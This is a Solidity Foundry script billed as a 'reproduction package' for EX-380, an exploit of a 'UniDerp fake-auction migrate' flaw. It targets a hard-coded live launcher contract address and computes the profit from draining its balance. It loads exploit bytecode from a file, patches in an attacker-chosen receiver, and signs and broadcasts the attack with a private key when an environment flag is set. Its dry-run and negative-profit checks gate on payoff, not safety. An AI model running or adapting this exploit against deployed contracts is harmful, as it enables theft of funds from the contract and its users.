// SPDX-License-Identifier: MIT
pragma solidity ^0.8.26;

interface Vm {
    function envString(string calldata name) external returns (string memory);
    function envUint(string calldata name) external returns (uint256);
    function envAddress(string calldata name) external returns (address);
    function envOr(string calldata name, string calldata defaultValue) external returns (string memory);
    function envOr(string calldata name, bool defaultValue) external returns (bool);
    function envOr(string calldata name, address defaultValue) external returns (address);
    function addr(uint256 privateKey) external returns (address);
    function startBroadcast(uint256 privateKey) external;
    function stopBroadcast() external;
    function deal(address who, uint256 newBalance) external;
    function readFile(string calldata path) external returns (string memory);
    function parseBytes(string calldata input) external pure returns (bytes memory);
}

contract ExploitFactory {
    receive() external payable {}

    function attack(bytes calldata creation) external payable returns (address created) {
        assembly {
            let ptr := mload(0x40)
            calldatacopy(ptr, creation.offset, creation.length)
            created := create(callvalue(), ptr, creation.length)
            mstore(0x00, created)
            return(0x00, 0x20)
        }
    }
}

/// @notice Guarded reproduction package for EX-380 (UniDerp fake-auction migrate).
/// NO-GO at current state: launcher balance 901,111,808 wei vs deployFee 690,000,000,000,000 wei.
contract EX380 {
    Vm constant vm = Vm(address(uint160(uint256(keccak256("hevm cheat code")))));

    address constant LAUNCHER = 0xb42B41140d921b621246016eC0ecb8dbE3216948;
    uint256 constant DEPLOY_FEE = 690000000000000; // 0x0002738d24e52000

    event Preflight(
        uint256 chainId,
        uint256 blockNumber,
        uint256 launcherBalanceWei,
        uint256 deployFeeWei,
        uint256 grossProceedsAtCurrentBalanceWei,
        uint256 netBeforeGasWei,
        uint256 breakEvenLauncherBalanceWei
    );
    event SimulatedAttack(address helper, address receiver, uint256 receiverBefore, uint256 receiverAfter, uint256 launcherAfter);

    function patchRecipient(bytes memory creation, address receiver) internal pure returns (bytes memory) {
        // Constructor args are the last 64 bytes: [launcher (32)][recipient (32)]. Replace low 20 bytes of recipient.
        assembly {
            mstore(add(creation, add(0x20, sub(mload(creation), 20))), shl(96, receiver))
        }
        return creation;
    }

    function run() external {
        string memory rpc = vm.envString("UNICHAIN_RPC");
        require(bytes(rpc).length > 0, "UNICHAIN_RPC required");
        uint256 bal = LAUNCHER.balance;
        (bool ok, bytes memory ret) = LAUNCHER.staticcall(abi.encodeWithSignature("deployFee()"));
        uint256 fee = (ok && ret.length >= 32) ? abi.decode(ret, (uint256)) : DEPLOY_FEE;
        uint256 gross = (bal * 98) / 100;
        uint256 breakEven = (fee * 100) / 98 + 1;
        emit Preflight(block.chainid, block.number, bal, fee, gross, gross > fee ? gross - fee : 0, breakEven);

        bool broadcast = keccak256(bytes(vm.envOr("CONFIRM_BROADCAST", string("NO")))) == keccak256("YES");
        bool simulate = keccak256(bytes(vm.envOr("SIMULATE_ATTACK", string("NO")))) == keccak256("YES");

        if (!broadcast && !simulate) {
            // Default --dry-run: read-only preflight, no state change, no sign/broadcast.
            return;
        }
        if (!broadcast) {
            require(keccak256(bytes(vm.envOr("ALLOW_NEGATIVE_EV", string("NO")))) == keccak256("YES"), "NO-GO: negative EV; set ALLOW_NEGATIVE_EV=YES to simulate");
        } else {
            require(keccak256(bytes(vm.envOr("ALLOW_NEGATIVE_EV", string("NO")))) == keccak256("YES"), "NO-GO: refusing broadcast of negative-EV tx unless ALLOW_NEGATIVE_EV=YES");
        }

        bytes memory creation = vm.parseBytes(vm.readFile("exploit_creation.hex"));
        address receiver;
        uint256 pk;
        if (broadcast) {
            pk = vm.envUint("PRIVATE_KEY");
            receiver = vm.envOr("RECEIVER", vm.addr(pk));
            creation = patchRecipient(creation, receiver);
            vm.startBroadcast(pk);
            ExploitFactory f = new ExploitFactory();
            address helper = f.attack{value: fee}(creation);
            vm.stopBroadcast();
            require(helper != address(0), "helper deployment failed");
        } else {
            receiver = vm.envOr("RECEIVER", address(0x000000000000000000000000000000000000bEEF));
            creation = patchRecipient(creation, receiver);
            ExploitFactory f = new ExploitFactory();
            vm.deal(address(f), fee);
            uint256 r0 = receiver.balance;
            address helper = f.attack{value: fee}(creation);
            require(helper != address(0), "helper deployment failed");
            emit SimulatedAttack(helper, receiver, r0, receiver.balance, LAUNCHER.balance);
        }
    }
}
